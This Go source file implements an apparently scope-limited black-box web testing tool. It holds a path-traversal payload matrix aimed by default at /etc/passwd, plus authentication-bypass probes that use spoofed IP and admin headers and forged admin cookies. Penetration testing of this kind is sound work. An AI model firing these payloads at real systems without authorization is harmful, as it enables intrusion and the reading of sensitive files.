package sift

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"sort"
	"strings"
)

func (t *blackboxWebTool) execRequest(ctx context.Context, client *http.Client, scope []string, st *blackboxState, a blackboxArgs) (string, error) {
	res, err := t.do(ctx, client, scope, a.Method, a.URL, a.Headers, a.Cookies, a.Body, a.BodyType)
	if err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	sig, seen := t.record(st, res, a.Headers, a.Cookies, a.Body)
	if err := t.saveState(st); err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%s %s -> %d %dB hash=%s class=%s previously_tested=%t\n", res.Method, res.URL, res.Status, res.Length, res.Hash, sig, seen)
	for k, v := range res.Headers {
		fmt.Fprintf(&b, "%s: %s\n", k, v)
	}
	if res.Location != "" {
		fmt.Fprintf(&b, "location: %s\n", res.Location)
	}
	if len(res.Body) > 0 {
		fmt.Fprintf(&b, "body:\n%s\n", res.preview())
	}
	fmt.Fprintf(&b, "coverage: %s", t.coverageLine(st))
	return b.String(), nil
}

func (t *blackboxWebTool) execPathMatrix(ctx context.Context, client *http.Client, scope []string, st *blackboxState, a blackboxArgs) (string, error) {
	base, err := url.Parse(a.URL)
	if err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	if !blackboxHostAllowed(scope, base) {
		return "", fmt.Errorf("%w: host %q is outside scope %v", ErrBlackboxScope, base.Host, scope)
	}
	param := strings.TrimSpace(a.Param)
	if param == "" {
		param = "path"
		if base.Query().Get("path") == "" {
			for k := range base.Query() {
				param = k
				break
			}
		}
	}
	targetFile := strings.TrimSpace(a.TargetFile)
	if targetFile == "" {
		targetFile = "/etc/passwd"
	}
	variants := a.Variants
	if len(variants) == 0 {
		variants = blackboxPathVariants(targetFile)
	}
	maxProbes := a.MaxProbes
	if maxProbes <= 0 {
		maxProbes = 40
	}
	if maxProbes > blackboxMaxProbes {
		maxProbes = blackboxMaxProbes
	}
	method := strings.ToUpper(strings.TrimSpace(a.Method))
	if method == "" {
		method = http.MethodGet
	}
	st.PathRuns++
	results := map[string]struct {
		payload string
		res     blackboxResponse
	}{}
	var order []string
	testedNow := 0
	skipped := 0
	for _, v := range variants {
		if testedNow >= maxProbes {
			break
		}
		probeURL := blackboxWithRawQuery(base, param, v)
		key := requestKey(method, probeURL, a.Cookies, a.Body, a.Headers)
		if _, done := st.Tested[key]; done {
			skipped++
			continue
		}
		res, err := t.do(ctx, client, scope, method, probeURL, a.Headers, a.Cookies, a.Body, a.BodyType)
		if err != nil {
			testedNow++
			order = append(order, "error:"+err.Error())
			continue
		}
		t.record(st, res, a.Headers, a.Cookies, a.Body)
		st.PathProbes++
		testedNow++
		sig := res.sig()
		if _, ok := results[sig]; !ok {
			results[sig] = struct {
				payload string
				res     blackboxResponse
			}{payload: v, res: res}
			order = append(order, sig)
		}
	}
	if err := t.saveState(st); err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	var b strings.Builder
	fmt.Fprintf(&b, "path_matrix: param=%s target_file=%s probes=%d skipped_tested=%d distinct_classes=%d\n", param, targetFile, testedNow, skipped, len(results))
	for _, sig := range order {
		if strings.HasPrefix(sig, "error:") {
			fmt.Fprintf(&b, "- error: %s\n", strings.TrimPrefix(sig, "error:"))
			continue
		}
		item := results[sig]
		fmt.Fprintf(&b, "- %s payload=%q status=%d len=%d\n", sig, item.payload, item.res.Status, item.res.Length)
		if prev, ok := st.Classes[sig]; ok && prev.SampleURL != item.res.URL && prev.Count > 1 {
			// keep output compact when many payloads return one class
		}
	}
	fmt.Fprintf(&b, "coverage: %s", t.coverageLine(st))
	return b.String(), nil
}

func blackboxWithRawQuery(base *url.URL, param, value string) string {
	parts := []string{}
	for _, pair := range strings.Split(base.RawQuery, "&") {
		if pair == "" {
			continue
		}
		name := pair
		if i := strings.IndexByte(pair, '='); i >= 0 {
			name = pair[:i]
		}
		decoded, _ := url.QueryUnescape(name)
		if decoded == param {
			continue
		}
		parts = append(parts, pair)
	}
	parts = append(parts, url.QueryEscape(param)+"="+value)
	u := *base
	u.RawQuery = strings.Join(parts, "&")
	u.Fragment = ""
	return u.String()
}

func blackboxPathVariants(targetFile string) []string {
	t := strings.TrimPrefix(targetFile, "/")
	slashes := strings.ReplaceAll(t, "/", "\\")
	base := []string{
		t,
		"/" + t,
		"//" + t,
		"///" + t,
		"../" + t,
		"../../" + t,
		"../../../" + t,
		"../../../../" + t,
		"docs/../../../../" + t,
		"..%2f" + t,
		"..%2f..%2f" + t,
		"..%2f..%2f..%2f" + t,
		"..%2f..%2f..%2f..%2f" + t,
		"..%252f" + t,
		"..%252f..%252f..%252f" + t,
		"..%252f..%252f..%252f..%252f" + t,
		"%2e%2e%2f%2e%2e%2f%2e%2e%2f" + t,
		"%252e%252e%252f%252e%252e%252f" + t,
		"....//" + t,
		"....//....//" + t,
		"....//....//....//" + t,
		"....//....//....//....//" + t,
		"..;/" + t,
		"..;/..;/..;/" + t,
		"..\\" + slashes,
		"..%5c" + strings.ReplaceAll(t, "/", "%5c"),
		"..%5c..%5c" + strings.ReplaceAll(t, "/", "%5c"),
		"..%c0%af..%c0%af" + t,
		"..%ef%bc%8f..%ef%bc%8f" + t,
		"..%00/" + t,
		"....\\" + slashes,
		"docs/....//....//....//..%2f" + t,
		"docs/../../files/../../" + t,
		"docs/../.././/..//..//" + t,
		"/srv/files/../../" + t,
		"/srv/files/../../../" + t,
		"file:///" + t,
		"file:" + targetFile,
		"~root/" + t,
		"${HOME}/" + t,
	}
	out := make([]string, 0, len(base))
	seen := map[string]bool{}
	for _, v := range base {
		if !seen[v] {
			seen[v] = true
			out = append(out, v)
		}
	}
	return out
}

func (t *blackboxWebTool) execAuthMatrix(ctx context.Context, client *http.Client, scope []string, st *blackboxState, a blackboxArgs) (string, error) {
	base := a.URL
	method := strings.ToUpper(strings.TrimSpace(a.Method))
	if method == "" {
		method = http.MethodGet
	}
	baseline, err := t.do(ctx, client, scope, method, base, a.Headers, a.Cookies, a.Body, a.BodyType)
	if err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	t.record(st, baseline, a.Headers, a.Cookies, a.Body)
	st.AuthRuns++
	baseSig := baseline.sig()
	type probe struct {
		desc   string
		method string
		url    string
		header map[string]string
		cookie string
	}
	cloneHeaders := func(extra map[string]string) map[string]string {
		h := map[string]string{}
		for k, v := range a.Headers {
			h[k] = v
		}
		for k, v := range extra {
			h[k] = v
		}
		return h
	}
	var probes []probe
	for _, m := range []string{http.MethodGet, http.MethodPost, http.MethodPut, http.MethodPatch, http.MethodDelete, http.MethodOptions, http.MethodHead} {
		probes = append(probes, probe{desc: "method=" + m, method: m, url: base, header: cloneHeaders(nil), cookie: a.Cookies})
	}
	overrideHeaders := map[string]string{
		"X-Forwarded-For":           "127.0.0.1",
		"X-Real-IP":                 "127.0.0.1",
		"X-Originating-IP":          "127.0.0.1",
		"X-Forwarded-Host":          "localhost",
		"X-Forwarded-Server":        "localhost",
		"X-Original-URL":            "/",
		"X-Rewrite-URL":             "/",
		"X-Forwarded-Prefix":        "/",
		"X-Custom-IP-Authorization": "127.0.0.1",
		"X-Admin":                   "true",
		"X-Authenticated-User":      "admin",
		"X-Remote-User":             "admin",
	}
	headerNames := make([]string, 0, len(overrideHeaders))
	for k := range overrideHeaders {
		headerNames = append(headerNames, k)
	}
	sort.Strings(headerNames)
	for _, k := range headerNames {
		probes = append(probes, probe{desc: "header " + k, method: method, url: base, header: cloneHeaders(map[string]string{k: overrideHeaders[k]}), cookie: a.Cookies})
	}
	for _, m := range []string{"X-HTTP-Method-Override: GET", "X-Method-Override: GET"} {
		k, v, _ := strings.Cut(m, ": ")
		probes = append(probes, probe{desc: "override " + m, method: method, url: base, header: cloneHeaders(map[string]string{k: v}), cookie: a.Cookies})
	}
	cookieValue := strings.TrimSpace(a.CookieValue)
	if cookieValue == "" {
		cookieValue = "admin"
	}
	for _, name := range []string{"session", "admin_session", "admin", "auth", "token", "sid", "sessionid", "admin_token", "admin_preview", "preview_session"} {
		probes = append(probes, probe{desc: "cookie " + name, method: method, url: base, header: cloneHeaders(nil), cookie: a.Cookies + "; " + name + "=" + cookieValue})
	}
	maxProbes := a.MaxProbes
	if maxProbes <= 0 {
		maxProbes = 40
	}
	if maxProbes > blackboxMaxProbes {
		maxProbes = blackboxMaxProbes
	}
	interesting := []string{}
	matched := 0
	ran := 0
	for _, p := range probes {
		if ran >= maxProbes {
			break
		}
		key := requestKey(p.method, p.url, p.cookie, a.Body, p.header)
		if _, done := st.Tested[key]; done {
			continue
		}
		res, err := t.do(ctx, client, scope, p.method, p.url, p.header, p.cookie, a.Body, a.BodyType)
		if err != nil {
			ran++
			continue
		}
		ran++
		t.record(st, res, p.header, p.cookie, a.Body)
		st.AuthProbes++
		if res.sig() == baseSig {
			matched++
			continue
		}
		line := fmt.Sprintf("%s -> %d %dB hash=%s body=%q", p.desc, res.Status, res.Length, res.Hash, oneLine(res.preview(), 160))
		interesting = append(interesting, line)
	}
	if err := t.saveState(st); err != nil {
		return "", fmt.Errorf("blackbox_web: %w", err)
	}
	var b strings.Builder
	fmt.Fprintf(&b, "auth_matrix: %s baseline=%d %dB hash=%s probes=%d same_as_baseline=%d interesting=%d\n", base, baseline.Status, baseline.Length, baseline.Hash, ran, matched, len(interesting))
	for _, line := range interesting {
		fmt.Fprintf(&b, "- %s\n", line)
	}
	if len(interesting) == 0 {
		fmt.Fprintln(&b, "no probe changed status, size, or body hash from the baseline")
	}
	fmt.Fprintf(&b, "coverage: %s", t.coverageLine(st))
	return b.String(), nil
}

func (t *blackboxWebTool) renderStatus(st *blackboxState) string {
	var b strings.Builder
	fmt.Fprintf(&b, "blackbox state: requests=%d endpoints=%d tested=%d classes=%d notes=%d\n", st.Requests, len(st.Endpoints), len(st.Tested), len(st.Classes), len(st.Notes))
	paths := make([]string, 0, len(st.Endpoints))
	for p := range st.Endpoints {
		paths = append(paths, p)
	}
	sort.Strings(paths)
	for _, p := range paths {
		ep := st.Endpoints[p]
		fmt.Fprintf(&b, "- %s methods=%v params=%v framework=%s\n", p, ep.Methods, ep.Params, ep.Framework)
	}
	if len(st.Notes) > 0 {
		fmt.Fprintln(&b, "notes:")
		for _, n := range st.Notes {
			fmt.Fprintf(&b, "- [%s] %s\n", n.Kind, n.Summary)
		}
	}
	classes := make([]string, 0, len(st.Classes))
	for sig := range st.Classes {
		classes = append(classes, sig)
	}
	sort.Strings(classes)
	for i, sig := range classes {
		if i >= 20 {
			fmt.Fprintf(&b, "- ... and %d more classes\n", len(classes)-20)
			break
		}
		c := st.Classes[sig]
		fmt.Fprintf(&b, "class %s sample=%s count=%d\n", sig, c.SampleURL, c.Count)
	}
	fmt.Fprintf(&b, "coverage: %s", t.coverageLine(st))
	return b.String()
}

func (t *blackboxWebTool) coverageLine(st *blackboxState) string {
	gaps := []string{}
	if st.PathRuns == 0 {
		gaps = append(gaps, "path-parameter matrix not run")
	}
	if st.AuthRuns == 0 {
		gaps = append(gaps, "auth-boundary matrix not run")
	}
	if st.InjectRuns == 0 {
		gaps = append(gaps, "injection matrix not run")
	}
	if st.RedirectRuns == 0 {
		gaps = append(gaps, "open-redirect matrix not run")
	}
	if st.IDORRuns == 0 {
		gaps = append(gaps, "two-identity IDOR matrix not run")
	}
	if len(st.Endpoints) == 0 {
		gaps = append(gaps, "no endpoint inventory yet")
	}
	if len(st.Notes) == 0 {
		gaps = append(gaps, "no hypothesis/dead-end notes recorded")
	}
	if len(gaps) == 0 {
		return "all tracked dimensions exercised\n"
	}
	return "untested: " + strings.Join(gaps, "; ") + "\n"
}
